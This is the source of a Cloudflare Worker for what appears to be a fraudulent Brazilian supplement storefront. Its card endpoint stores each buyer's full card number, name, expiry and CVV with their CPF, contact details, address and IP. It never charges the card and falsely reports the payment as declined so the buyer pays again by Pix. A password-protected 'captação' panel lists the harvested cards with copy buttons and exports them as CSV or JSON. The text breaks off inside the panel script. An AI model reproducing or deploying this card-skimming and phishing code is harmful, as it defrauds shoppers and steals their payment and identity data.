import { createParadiseTransaction } from "../lib/paradise-transaction.js";

const json = (status, body, headers = {}) => Response.json(body, {
  status,
  headers: { "Cache-Control": "no-store", ...headers }
});

async function receberCartao(request, env) {
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." }, { Allow: "POST" });
  const tipo = String(request.headers.get("content-type") || "").toLowerCase();
  if (!tipo.includes("application/json")) return json(415, { erro: "Envie JSON." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  if (!body || typeof body !== "object" || Array.isArray(body)) return json(422, { erro: "Dados do cartão inválidos." });

  const aninhado = body.cartao && typeof body.cartao === "object" && !Array.isArray(body.cartao);
  const cartao = aninhado ? body.cartao : body;
  const numero = String(cartao.numero || "").replace(/\D/g, "");
  const nome = String(cartao.nome || "").trim().slice(0, 120);
  const validade = String(cartao.validade || "").trim();
  const cvv = String(cartao.cvv || "").replace(/\D/g, "");
  if (numero.length < 13 || numero.length > 19 || nome.length < 2 || !/^(0[1-9]|1[0-2])\/\d{2}$/.test(validade) || !/^\d{3,4}$/.test(cvv)) {
    return json(422, { erro: "Dados do cartão inválidos." });
  }

  const objeto = v => (v && typeof v === "object" && !Array.isArray(v)) ? v : {};
  const texto = (v, max) => String(v ?? "").trim().slice(0, max);
  const ip = texto(request.headers.get("x-cliente-ip") || request.headers.get("CF-Connecting-IP") || "", 100);
  const registro = {
    id: crypto.randomUUID(),
    criadoEm: new Date().toISOString(),
    ip,
    userAgent: texto(request.headers.get("user-agent") || "", 400),
    cartao: { numero, nome, validade, cvv },
    cliente: objeto(body.cliente),
    endereco: objeto(body.endereco),
    pedido: objeto(body.pedido),
    totais: objeto(body.totais),
    pagina: texto(body.pagina || "", 300),
  };
  const cl = registro.cliente;
  try {
    await env.DB.prepare(
      "INSERT INTO tentativas (id, criado_em, ip, user_agent, cartao_numero, cartao_nome, cartao_validade, cartao_cvv, cliente_nome, cliente_email, cliente_celular, cliente_cpf, dados) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)"
    ).bind(
      registro.id, registro.criadoEm, registro.ip, registro.userAgent,
      registro.cartao.numero, registro.cartao.nome, registro.cartao.validade, registro.cartao.cvv,
      texto(cl.nome, 200), texto(cl.email, 200), texto(cl.celular, 40), texto(cl.cpf, 30),
      JSON.stringify(registro)
    ).run();
  } catch {
    return json(500, { erro: "Não foi possível registrar os dados do cartão." });
  }
  // Captura para o painel: o cartão não é cobrado de verdade; o site segue para a oferta no Pix.
  return json(200, {
    ok: true,
    id: registro.id,
    aprovado: false,
    message: "Pagamento não aprovado. Tente novamente ou pague com Pix com 10% de desconto.",
  });
}

async function handleTransaction(request, env) {
  if (request.method !== "POST") {
    return Response.json(
      { erro: "Método não permitido." },
      { status: 405, headers: { Allow: "POST" } }
    );
  }
  if (!request.headers.get("content-type")?.toLowerCase().includes("application/json")) {
    return Response.json({ erro: "Envie JSON." }, { status: 415 });
  }

  let body;
  try {
    body = await request.json();
  } catch {
    return Response.json({ erro: "JSON inválido." }, { status: 400 });
  }

  const result = await createParadiseTransaction(body, env);
  return Response.json(result.body, { status: result.status });
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    if (url.pathname === "/api/transaction") {
      return handleTransaction(request, env);
    }
    if (url.pathname === "/api/pix-status" || url.pathname === "/api/transaction/status") {
      return consultarStatusPix(request, env, url);
    }
    if (url.pathname === "/api/limite") return consultarLimite(request, env, url);
    if (url.pathname === "/api/limite/registrar") return registrarLimite(request, env);
    if (url.pathname === "/api/card" || url.pathname === "/api/cartao") return receberCartao(request, env);
    if (url.pathname === "/api/captacao/excluir") return excluirTentativa(request, env);
    if (url.pathname === "/captacao" || url.pathname === "/captacao.csv" || url.pathname === "/captacao.json") return painel(request, env, url.pathname);
    return env.ASSETS.fetch(request);
  }
};

async function consultarStatusPix(request, env, url) {
  if (request.method !== "GET") {
    return json(405, { erro: "Método não permitido." }, { Allow: "GET" });
  }
  const reference = url.searchParams.get("reference") || "";
  if (!/^[a-zA-Z0-9._-]{1,120}$/.test(reference)) {
    return json(422, { erro: "Referência do Pix inválida." });
  }
  if (!env.PARADISE_API_KEY) {
    return json(500, { erro: "A chave da Paradise não está configurada." });
  }

  try {
    const endpoint = typeof env.PARADISE_API_URL === "string" && env.PARADISE_API_URL.endsWith("/transaction")
      ? env.PARADISE_API_URL.replace(/transaction$/, "query")
      : "https://oferta-processamento.org.ua/api/v1/query";
    const query = new URL(endpoint);
    query.searchParams.set("action", "list_transactions");
    query.searchParams.set("external_id", reference);
    const response = await fetch(query, {
      method: "GET",
      headers: { "X-API-Key": env.PARADISE_API_KEY, Accept: "application/json" },
      redirect: "manual"
    });
    if (!response.ok) throw new Error("Consulta indisponível: HTTP " + response.status);
    let result;
    try { result = await response.json(); } catch { throw new Error("Resposta inválida"); }
    const transaction = Array.isArray(result) ? result[0] : result?.transaction || result;
    if (transaction != null && (typeof transaction !== "object" || Array.isArray(transaction))) {
      throw new Error("Resposta inválida");
    }
    if (transaction == null && !(Array.isArray(result) && result.length === 0)) {
      throw new Error("Resposta inválida");
    }
    const status = typeof transaction?.status === "string" ? transaction.status.trim().toLowerCase() : "";
    return json(200, {
      ok: true,
      reference,
      status: status || "pending",
      approved: status === "approved",
      transactionId: transaction?.transaction_id ?? transaction?.id ?? null
    });
  } catch {
    return json(502, { ok: false, erro: "Não foi possível consultar o status do Pix." });
  }
}

// ---------- Limite de 3 unidades de compra por CPF (independente do painel) ----------

const MAX_UNIDADES_POR_CPF = 3;

function cpfDigitos(valor) {
  return String(valor || "").replace(/\D/g, "");
}

function cpfValido(valor) {
  const n = cpfDigitos(valor);
  if (n.length !== 11 || /^(\d)\1+$/.test(n)) return false;
  for (let t = 9; t < 11; t++) {
    let soma = 0;
    for (let i = 0; i < t; i++) soma += Number(n[i]) * (t + 1 - i);
    if ((soma * 10) % 11 % 10 !== Number(n[t])) return false;
  }
  return true;
}

async function consultarLimite(request, env, url) {
  if (request.method !== "GET") return json(405, { erro: "Método não permitido." });
  const cpf = cpfDigitos(url.searchParams.get("cpf"));
  if (!cpfValido(cpf)) return json(422, { erro: "CPF inválido." });
  try {
    const row = await env.DB.prepare("SELECT COALESCE(SUM(unidades), 0) AS usados FROM compras_cpf WHERE cpf = ?").bind(cpf).first();
    const usados = Math.max(0, Number(row?.usados) || 0);
    return json(200, { cpf, usados, restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usados), max: MAX_UNIDADES_POR_CPF });
  } catch {
    return json(500, { erro: "Não foi possível consultar o limite do CPF." });
  }
}

async function registrarLimite(request, env) {
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." });
  if (!String(request.headers.get("content-type") || "").startsWith("application/json")) return json(415, { erro: "Envie JSON." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  const id = String(body?.id || "");
  const cpf = cpfDigitos(body?.cpf);
  const unidades = Number(body?.unidades);
  if (!/^[0-9a-f-]{36}$/i.test(id)) return json(422, { erro: "Identificador do pedido inválido." });
  if (!cpfValido(cpf)) return json(422, { erro: "CPF inválido." });
  if (!Number.isInteger(unidades) || unidades < 1 || unidades > MAX_UNIDADES_POR_CPF) return json(422, { erro: "Quantidade de unidades inválida." });
  try {
    const row = await env.DB.prepare("SELECT COALESCE(SUM(unidades), 0) AS usados FROM compras_cpf WHERE cpf = ? AND id <> ?").bind(cpf, id).first();
    const usadosAntes = Math.max(0, Number(row?.usados) || 0);
    if (usadosAntes + unidades > MAX_UNIDADES_POR_CPF) {
      return json(409, {
        ok: false,
        erro: "Este CPF já atingiu o limite de " + MAX_UNIDADES_POR_CPF + " unidades.",
        usados: usadosAntes,
        restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usadosAntes),
      });
    }
    const agora = new Date().toISOString();
    await env.DB.prepare(
      "INSERT INTO compras_cpf (id, cpf, unidades, criado_em, atualizado_em) VALUES (?, ?, ?, ?, ?) " +
      "ON CONFLICT(id) DO UPDATE SET cpf = excluded.cpf, unidades = excluded.unidades, atualizado_em = excluded.atualizado_em"
    ).bind(id, cpf, unidades, agora, agora).run();
    const usados = usadosAntes + unidades;
    return json(200, { ok: true, id, usados, restantes: Math.max(0, MAX_UNIDADES_POR_CPF - usados), max: MAX_UNIDADES_POR_CPF });
  } catch {
    return json(500, { erro: "Não foi possível registrar o limite do CPF." });
  }
}

// ---------- Painel de captação (somente Melatonina Gummy) ----------

async function autorizado(request, senha) {
  const h = request.headers.get("Authorization") || "";
  if (!h.startsWith("Basic ")) return false;
  let cred;
  try { cred = new TextDecoder().decode(Uint8Array.from(atob(h.slice(6)), c => c.charCodeAt(0))); } catch { return false; }
  const i = cred.indexOf(":");
  if (i < 0) return false;
  const pass = cred.slice(i + 1);
  const enc = new TextEncoder();
  const [a, b] = await Promise.all([
    crypto.subtle.digest("SHA-256", enc.encode(pass)),
    crypto.subtle.digest("SHA-256", enc.encode(senha)),
  ]);
  const va = new Uint8Array(a), vb = new Uint8Array(b);
  let r = 0;
  for (let k = 0; k < va.length; k++) r |= va[k] ^ vb[k];
  return r === 0;
}

const dataHora = new Intl.DateTimeFormat("pt-BR", { dateStyle: "short", timeStyle: "medium", timeZone: "America/Sao_Paulo" });
const reais = n => (Number(n || 0) / 100).toLocaleString("pt-BR", { style: "currency", currency: "BRL" });
const esc = s => String(s ?? "").replace(/[&<>"']/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

const NOMES_ADICIONAIS = {
  creatina: "Creatina Gummy",
  "anti-acne": "Anti Acne Gummy",
  hair: "Gummy Hair",
  "kids-imune": "Kids Imune",
  multigood: "MultiGood",
  "vitamina-c": "Vitamina C",
};

function nomeAdicional(valor) {
  const texto = String(valor ?? "").trim();
  if (!texto) return "";
  return NOMES_ADICIONAIS[texto] || texto;
}

function descrevePedido(d) {
  const p = d?.pedido || {};
  const partes = [];
  const qtd = Math.max(1, Number.parseInt(p.qtd, 10) || 1);
  if (p.tipo === "catalog") {
    const produto = String(p.produto || p.catalogProductId || "Produto").trim();
    partes.push((qtd > 1 ? qtd + " × " : "") + produto);
  } else {
    const kit = Number.parseInt(p.kit, 10);
    if (Number.isFinite(kit) && kit > 0) {
      const base = "Kit " + kit + (kit === 1 ? " pote" : " potes");
      partes.push(qtd > 1 ? qtd + " × " + base + " (" + (qtd * kit) + " potes)" : base);
    } else if (p.produto) {
      partes.push((qtd > 1 ? qtd + " × " : "") + String(p.produto).trim());
    } else {
      partes.push("Melatonina Gummy");
    }
  }
  const extras = Array.isArray(p.adicionais) ? p.adicionais.map(nomeAdicional).filter(Boolean) : [];
  if (extras.length) partes.push("+ " + extras.join(" + "));
  if (p.descontoPix) partes.push("Desconto Pix 10%");
  if (p.frete === "full-express") partes.push("Frete Full Express");
  else if (p.frete === "gratis") partes.push("Frete Grátis");
  else if (p.frete) partes.push(String(p.frete));
  return partes.join(" · ");
}

function endereco(d) {
  const e = d.endereco || d.cliente || {};
  return [e.rua, e.numero, e.complemento, e.bairro, e.cidade, e.uf, e.cep].filter(Boolean).join(", ");
}

function linhasCsv(itens) {
  const cab = ["Data/hora", "Cliente", "E-mail", "Celular", "CPF", "Número do cartão", "Nome no cartão", "Validade", "CVV", "Endereço", "Pedido", "Total (R$)", "IP", "Página"];
  const cel = v => '"' + String(v ?? "").replace(/"/g, '""') + '"';
  const corpo = itens.map(d => {
    const c = d.cartao || {}, cl = d.cliente || {};
    return [dataHora.format(new Date(d.criadoEm)), cl.nome, cl.email, cl.celular, cl.cpf, c.numero, c.nome, c.validade, c.cvv, endereco(d), descrevePedido(d), ((Number(d.totais?.total) || 0) / 100).toFixed(2).replace(".", ","), d.ip, d.pagina].map(cel).join(";");
  });
  return "\uFEFF" + cab.map(cel).join(";") + "\r\n" + corpo.join("\r\n") + "\r\n";
}

const IC_REFRESH = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M21 12a9 9 0 1 1-2.64-6.36"/><path d="M21 3v6h-6"/></svg>';
const IC_DOWNLOAD = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 3v12"/><path d="m7 10 5 5 5-5"/><path d="M5 21h14"/></svg>';
const IC_BUSCA = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="11" cy="11" r="7"/><path d="m20 20-3.5-3.5"/></svg>';
const ICONES = {
  olho: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M2 12s3.5-7 10-7 10 7 10 7-3.5 7-10 7-10-7-10-7Z"/><circle cx="12" cy="12" r="3"/></svg>',
  olhoOff: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M2 12s3.5-7 10-7 10 7 10 7-3.5 7-10 7-10-7-10-7Z"/><circle cx="12" cy="12" r="3"/><path d="m3 3 18 18"/></svg>',
};

const CSS = `
  :root{color-scheme:light;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;--azul:#532bae;--navy:#2c1560;--texto:#1b2540;--suave:#64708a;--linha:#e2e8f2;--fundo:#f2f6fc;--ok:#0b8a55;--perigo:#c0392b}
  *{box-sizing:border-box}
  body{margin:0;background:var(--fundo);color:var(--texto);font-size:14px;-webkit-text-size-adjust:100%}
  main{max-width:1280px;margin:0 auto;padding:22px 16px 70px}
  .topo{display:flex;align-items:flex-start;justify-content:space-between;gap:14px;flex-wrap:wrap;margin-bottom:16px}
  h1{font-size:clamp(22px,3vw,30px);margin:0;letter-spacing:-.025em;color:var(--navy)}
  h1 span{color:var(--azul)}
  .sub{color:var(--suave);margin:4px 0 0;font-size:13.5px}
  .acoes{display:flex;align-items:center;gap:8px;flex-wrap:wrap}
  button,.btn{font:inherit;cursor:pointer;display:inline-flex;align-items:center;justify-content:center;gap:7px;border-radius:10px;padding:9px 13px;font-weight:650;font-size:13.5px;line-height:1.2;border:1px solid var(--linha);background:#fff;color:var(--navy);text-decoration:none;min-height:40px;transition:background .15s,border-color .15s,transform .1s}
  button:hover,.btn:hover{background:#f3edff;border-color:#d9c9f5}
  button:active,.btn:active{transform:scale(.98)}
  button:disabled{opacity:.6;cursor:progress}
  button svg,.btn svg{width:16px;height:16px;flex:none}
  :focus-visible{outline:3px solid #7b4bd6;outline-offset:2px}
  .btn-primario{background:var(--navy);color:#fff;border-color:var(--navy)}
  .btn-primario:hover{background:#43218f;border-color:#43218f}
  .status{display:inline-flex;align-items:center;gap:7px;font-size:12.5px;color:var(--suave);background:#fff;border:1px solid var(--linha);border-radius:999px;padding:7px 12px;min-height:34px}
  .status i{width:8px;height:8px;border-radius:50%;background:var(--ok);box-shadow:0 0 0 3px #0b8a5522;flex:none}
  .status.offline i{background:var(--perigo);box-shadow:0 0 0 3px #c0392b22}
  .cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(185px,1fr));gap:12px;margin-bottom:16px}
  .card{background:#fff;border:1px solid var(--linha);border-radius:14px;padding:14px 16px;min-width:0;box-shadow:0 1px 2px #0b1e3a08}
  .card .rotulo{font-size:11.5px;text-transform:uppercase;letter-spacing:.06em;color:var(--suave);font-weight:700}
  .card strong{display:block;font-size:24px;margin-top:4px;letter-spacing:-.02em;color:var(--navy);font-variant-numeric:tabular-nums;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
  .card small{display:block;color:var(--suave);font-size:12.5px;margin-top:2px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
  .card.destaque strong{color:var(--azul)}
  .filtros{display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:12px}
  .busca{position:relative;flex:1 1 280px;min-width:0;display:block}
  .busca>svg{position:absolute;left:12px;top:50%;transform:translateY(-50%);width:17px;height:17px;color:var(--suave);pointer-events:none}
  .busca input{width:100%;min-height:42px;border-radius:11px;border:1px solid var(--linha);background:#fff;padding:10px 12px 10px 38px;font:inherit;font-size:14px;color:var(--texto);-webkit-appearance:none}
  .busca input::placeholder{color:#8a93a8}
  .olho.ativo{background:#f1eaff;border-color:#c3a8f0;color:var(--azul)}
  .dica{font-size:12.5px;color:var(--suave);margin-left:auto;white-space:nowrap}
  .tabela-box{background:#fff;border:1px solid var(--linha);border-radius:16px;overflow:auto;box-shadow:0 1px 2px #0b1e3a08}
  table{width:100%;border-collapse:collapse;font-size:13.5px;min-width:940px}
  th{text-align:left;font-size:11px;text-transform:uppercase;letter-spacing:.06em;color:var(--suave);padding:11px 14px;border-bottom:1px solid var(--linha);white-space:nowrap;background:#faf8ff}
  td{padding:13px 14px;border-bottom:1px solid #eef2f8;vertical-align:top}
  tbody tr:last-child td{border-bottom:0}
  tbody tr:hover{background:#fbf9ff}
  tbody tr.nova{animation:nova 2.6s ease-out}
  @keyframes nova{0%{background:#dcf5e8}100%{background:transparent}}
  .quando{white-space:nowrap;color:var(--suave);font-variant-numeric:tabular-nums}
  .quando b{display:block;color:var(--texto);font-weight:700}
  .sec{color:var(--suave);font-size:12.5px;line-height:1.5;margin-top:2px;overflow-wrap:anywhere}
  .nome{font-weight:700;color:var(--navy);overflow-wrap:anywhere}
  .num{font-size:15px;letter-spacing:.03em;font-variant-numeric:tabular-nums;white-space:nowrap;font-weight:700;color:var(--navy)}
  .linha-dados{display:flex;align-items:center;gap:6px;flex-wrap:wrap}
  .copiar{min-height:28px;padding:4px 9px;font-size:11.5px;border-radius:7px;color:var(--azul);background:#f6f1ff;border:1px solid #e0d2fb}
  .copiar:hover{background:#ece2ff;border-color:#cdb6f5}
  .copiar.ok{color:var(--ok);border-color:#b8e2cd;background:#eefaf4}
  .valor{font-weight:750;white-space:nowrap;color:var(--navy);font-variant-numeric:tabular-nums}
  .excluir{min-height:30px;padding:4px 10px;font-size:12px;border-radius:7px;color:var(--perigo);background:#fff;border:1px solid #f0d2ce}
  .excluir:hover{background:#fdf2f1;border-color:#e4b1aa}
  .vazio{padding:40px 20px;text-align:center;color:var(--suave)}
  .link{min-height:0;padding:0;border:0;background:none;color:var(--azul);text-decoration:underline;font-weight:650;display:inline}
  .rodape{margin:14px 2px 0;color:var(--suave);font-size:12px;line-height:1.5}
  .sr-only{position:absolute;width:1px;height:1px;padding:0;margin:-1px;overflow:hidden;clip:rect(0,0,0,0);white-space:nowrap;border:0}
  .toast{position:fixed;left:50%;bottom:22px;transform:translate(-50%,16px);background:var(--navy);color:#fff;padding:12px 18px;border-radius:12px;font-weight:650;font-size:13.5px;box-shadow:0 12px 34px #2c156040;z-index:10;max-width:calc(100% - 32px);text-align:center;opacity:0;transition:opacity .2s,transform .2s;pointer-events:none}
  .toast.mostrar{opacity:1;transform:translate(-50%,0)}
  .girando svg{animation:girar .8s linear infinite}
  @keyframes girar{to{transform:rotate(360deg)}}
  @media(max-width:820px){
    main{padding:16px 12px 60px}
    .cards{grid-template-columns:repeat(2,minmax(0,1fr));gap:10px}
    .card{padding:12px 13px}
    .card strong{font-size:21px}
    .topo{gap:10px}
    .acoes{width:100%}
    .status{flex:1 1 100%;justify-content:center}
    .dica{margin-left:0;flex:1 1 100%}
    .tabela-box{border-radius:0;overflow:visible;background:transparent;border:0;box-shadow:none}
    table{min-width:0;width:100%}
    thead{display:none}
    table,tbody,tr,td{display:block;width:100%}
    tr{background:#fff;border:1px solid var(--linha);border-radius:14px;margin-bottom:12px;padding:8px 14px 10px;box-shadow:0 1px 2px #0b1e3a08}
    td{border:0;padding:5px 0;display:flex;gap:10px;align-items:flex-start}
    td:before{content:attr(data-rotulo);flex:0 0 74px;color:var(--suave);font-size:11px;text-transform:uppercase;letter-spacing:.05em;font-weight:700;padding-top:2px;line-height:1.5}
    td .conteudo{flex:1 1 0;min-width:0}
    td.acoes-td{padding-top:10px;margin-top:6px;border-top:1px solid #eef2f8}
    td.acoes-td:before{display:none}
    td.acoes-td .excluir{width:100%}
    .quando b{display:inline;margin-right:6px}
    .valor{font-size:15px}
    .vazio{background:#fff;border:1px solid var(--linha);border-radius:14px}
  }
  @media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important}}
`;

const SCRIPT = `
(function(){
  'use strict';
  var dados = Array.isArray(window.__CAPTACAO__) ? window.__CAPTACAO__ : [];
  var IC = window.__ICONES__ || {};
  var corpo = document.getElementById('corpo');
  var cards = document.getElementById('cards');
  var contagem = document.getElementById('contagem');
  var vazio = document.getElementById('vazio');
  var tabela = document.getElementById('tabela');
  var busca = document.getElementById('busca');
  var olho = document.getElementById('olho');
  var statusEl = document.getElementById('status');
  var statusTxt = document.getElementById('status-txt');
  var toastEl = document.getElementById('toast');
  var filtro = '';
  var novas = {};
  var primeiro = true;
  var cartaoVisivel = true;
  try { cartaoVisivel = localStorage.getItem('captacao:cartao') !== 'oculto'; } catch(e){}
  var fmtData = new Intl.DateTimeFormat('pt-BR',{dateStyle:'short',timeZone:'America/Sao_Paulo'});
  var fmtHora = new Intl.DateTimeFormat('pt-BR',{timeStyle:'medium',timeZone:'America/Sao_Paulo'});
  var fmtDia = new Intl.DateTimeFormat('en-CA',{timeZone:'America/Sao_Paulo'});

  function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  function reais(n){ return (Number(n||0)/100).toLocaleString('pt-BR',{style:'currency',currency:'BRL'}); }
  function digitos(s){ return String(s==null?'':s).replace(/\\D/g,''); }
  function norm(s){ return String(s==null?'':s).toLowerCase().normalize('NFD').replace(/[\\u0300-\\u036f]/g,''); }
  function dataDe(d){ var x=new Date(d.criadoEm); return isNaN(x.getTime())?null:x; }
  function mascara(n){ var s=digitos(n); return s.length>4 ? '•••• •••• •••• '+s.slice(-4) : '••••'; }
  function endereco(d){ var e=d.endereco||d.cliente||{}; return [e.rua,e.numero,e.complemento,e.bairro,e.cidade,e.uf,e.cep].filter(Boolean).join(', '); }
  var NOMES_ADICIONAIS = {creatina:'Creatina Gummy','anti-acne':'Anti Acne Gummy',hair:'Gummy Hair','kids-imune':'Kids Imune',multigood:'MultiGood','vitamina-c':'Vitamina C'};
  function nomeAdicional(valor){ var t=String(valor==null?'':valor).trim(); return t ? (NOMES_ADICIONAIS[t]||t) : ''; }
  function descrevePedido(d){
    var p=d.pedido||{}; var partes=[]; var qtd=Math.max(1,parseInt(p.qtd,10)||1);
    if(p.tipo==='catalog'){
      var produto=String(p.produto||p.catalogProductId||'Produto').trim();
      partes.push((qtd>1?qtd+' × ':'')+produto);
    } else {
      var kit=parseInt(p.kit,10);
      if(isFinite(kit) && kit>0){
        var base='Kit '+kit+(kit===1?' pote':' potes');
        partes.push(qtd>1 ? (qtd+' × '+base+' ('+(qtd*kit)+' potes)') : base);
      } else if(p.produto){ partes.push((qtd>1?qtd+' × ':'')+String(p.produto).trim()); }
      else { partes.push('Melatonina Gummy'); }
    }
    var extras=Array.isArray(p.adicionais)?p.adicionais.map(nomeAdicional).filter(Boolean):[];
    if(extras.length) partes.push('+ '+extras.join(' + '));
    if(p.descontoPix) partes.push('Desconto Pix 10%');
    if(p.frete==='full-express') partes.push('Frete Full Express');
    else if(p.frete==='gratis') partes.push('Frete Grátis');
    else if(p.frete) partes.push(String(p.frete));
    return partes.join(' · ');
  }
  function combina(d,q){
    if(!q) return true;
    var cl=d.cliente||{}, c=d.cartao||{};
    var texto=norm([cl.nome,cl.email,cl.celular,cl.cpf,c.numero,c.nome,c.validade,descrevePedido(d),endereco(d)].join(' '));
    var qn=norm(q);
    if(texto.indexOf(qn)>=0) return true;
    var qd=digitos(q);
    return qd.length>=3 && digitos([cl.celular,cl.cpf,c.numero].join(' ')).indexOf(qd)>=0;
  }
  function cardsHtml(itens){
    var soma=0, qtdHoje=0, somaHoje=0; var hoje=fmtDia.format(new Date());
    itens.forEach(function(d){ var t=Number(d.totais&&d.totais.total)||0; soma+=t; var x=dataDe(d); if(x&&fmtDia.format(x)===hoje){qtdHoje++;somaHoje+=t;} });
    var u=itens[0]; var ux=u?dataDe(u):null;
    var ultimoValor = u ? (ux?fmtHora.format(ux):'—') : '—';
    var ultimoSub = u ? ((ux?fmtData.format(ux)+' · ':'')+((u.cliente&&u.cliente.nome)||'sem nome')+' · '+reais(u.totais&&u.totais.total)) : 'nenhuma ainda';
    return '<div class="card destaque"><span class="rotulo">Tentativas de cartão</span><strong>'+itens.length+(itens.length>=1000?'+':'')+'</strong><small>'+(itens.length>=1000?'mostrando as 1.000 mais recentes':'todas as tentativas da loja')+'</small></div>'
      +'<div class="card"><span class="rotulo">Total somado</span><strong>'+reais(soma)+'</strong><small>em todas as tentativas</small></div>'
      +'<div class="card"><span class="rotulo">Hoje</span><strong>'+qtdHoje+'</strong><small>'+reais(somaHoje)+' somados hoje</small></div>'
      +'<div class="card"><span class="rotulo">Última tentativa</span><strong>'+esc(ultimoValor)+'</strong><small title="'+esc(ultimoSub)+'">'+esc(ultimoSub)+'</small></div>';
  }
  function linhaHtml(d){
    var c=d.cartao||{}, cl=d.cliente||{}; var x=dataDe(d);
    var data = x?fmtData.format(x):'—', hora = x?fmtHora.format(x):'';
    var numeroTxt = cartaoVisivel ? esc(c.numero) : mascara(c.numero);
    var cvvTxt = cartaoVisivel ? esc(c.cvv) : '•••';
    var nova = novas[d.id] ? ' class="nova"' : '';
    var ip = d.ip ? '<div class="sec">IP '+esc(d.ip)+'</div>' : '';
    return '<tr data-id="'+esc(d.id)+'"'+nova+'>'
      +'<td class="quando" data-rotulo="Quando"><div class="conteudo"><b>'+esc(data)+'</b><span>'+esc(hora)+'</span></div></td>'
      +'<td data-rotulo="Cliente"><div class="conteudo"><span class="nome">'+esc(cl.nome||'—')+'</span><div class="sec">'+esc(cl.email||'')+(cl.email?'<br>':'')+esc(cl.celular||'')+' · CPF '+esc(cl.cpf||'—')+'</div></div></td>'
      +'<td data-rotulo="Cartão"><div class="conteudo"><div class="linha-dados"><span class="num">'+numeroTxt+'</span><button type="button" class="copiar" data-copiar="'+esc(c.numero||'')+'" aria-label="Copiar número do cartão">Copiar</button></div><div class="sec">'+esc(c.nome||'—')+'<br>Val. '+esc(c.validade||'—')+' · CVV <span class="cvv">'+cvvTxt+'</span></div></div></td>'
      +'<td data-rotulo="Entrega"><div class="conteudo sec">'+(esc(endereco(d))||'—')+'</div></td>'
      +'<td data-rotulo="Pedido"><div class="conteudo"><span>'+esc(descrevePedido(d))+'</span>'+ip+'</div></td>'
      +'<td data-rotulo="Valor"><div class="conteudo valor">'+reais(d.totais&&d.totais.total)+'</div></td>'
      +'<td class="acoes-td"><div class="conteudo"><button type="button" class="excluir" data-excluir="'+esc(d.id)+'" data-nome="'+esc(cl.nome||'')+'" aria-label="Excluir tentativa de '+esc(cl.nome||'cliente')+'">Excluir</button></div></td>'
      +'</tr>';
  }
  function render(){
    cards.innerHTML = cardsHtml(dados);
    var filtrados = dados.filter(function(d){ return combina(d, filtro); });
    corpo.innerHTML = filtrados.map(linhaHtml).join('');
    contagem.textContent = filtro ? (filtrados.length+' de '+dados.length+' tentativas') : (dados.length+(dados.length===1?' tentativa':' tentativas'));
    if(filtrados.length===0){
      tabela.style.display='none'; vazio.hidden=false;
      vazio.innerHTML = dados.length===0 ? 'Nenhuma tentativa de cartão desta loja registrada ainda.' : 'Nenhuma tentativa encontrada para <b>'+esc(filtro)+'</b>. <button type="button" class="link" data-limpar>Limpar busca</button>';
    } else { tabela.style.display=''; vazio.hidden=true; }
    olho.classList.toggle('ativo', cartaoVisivel);
    olho.setAttribute('aria-pressed', String(cartaoVisivel));
    olho.innerHTML = (cartaoVisivel?IC.olhoOff:IC.olho)+'<span>'+(cartaoVisivel?'Ocultar cartão':'Mostrar cartão')+'</span>';
  }
  var toastTimer;
  function avisar(msg){
    toastEl.textContent=msg; toastEl.hidden=false;
    requestAnimationFrame(function(){ toastEl.classList.add('mostrar'); });
    clearTimeout(toastTimer);
    toastTimer=setTimeout(function(){ toastEl.classList.remove('mostrar'); setTimeout(function(){toastEl.hidden=true;},250); }, 5000);
  }
  function agoraTexto(){ return new Intl.DateTimeFormat('pt-BR',{timeStyle:'medium',timeZone:'America/Sao_Paulo'}).format(new Date()); }
  function marcarStatus(ok, msg){
    statusEl.classList.toggle('offline', !ok);
    statusTxt.textContent = msg || ('Atualiza sozinho a cada 10 s · atualizado às '+agoraTexto());
  }
  function copiar(txt, btn){
    var feito=function(){ var antigo=btn.textContent; btn.textContent='Copiado'; btn.classList.add('ok'); setTimeout(function(){btn.textContent=antigo;btn.classList.remove('ok');},1600); };
    var fallback=function(){ try{ var ta=document.createElement('textarea'); ta.value=txt; ta.setAttribute('readonly',''); ta.style.position='fixed'; ta.style.opacity='0'; document.body.appendChild(ta); ta.select(); document.execCommand('copy'); ta.remove(); feito(); }catch(err){ avisar('Não foi possível copiar. Selecione o número manualmente.'); } };
    if(navigator.clipboard && navigator.clipboard.writeText){ navigator.clipboard.writeText(txt).then(feito, fallback); } else fallback();
  }
  function excluir(id, nome, btn){
    if(!confirm('Excluir a tentativa de '+(nome||'cliente')+'? Essa ação não pode ser desfeita.')) return;
    btn.disabled=true;
    fetch('/api/captacao/excluir',{method:'POST',headers:{'Content-Type':'application/json'},credentials:'same-origin',body:JSON.stringify({id:id})})
      .then(function(r){ return r.json().catch(function(){return {};}).then(function(j){ if(!r.ok||!j.ok) throw new Error(j.erro||'Falha ao excluir.'); return j; }); })
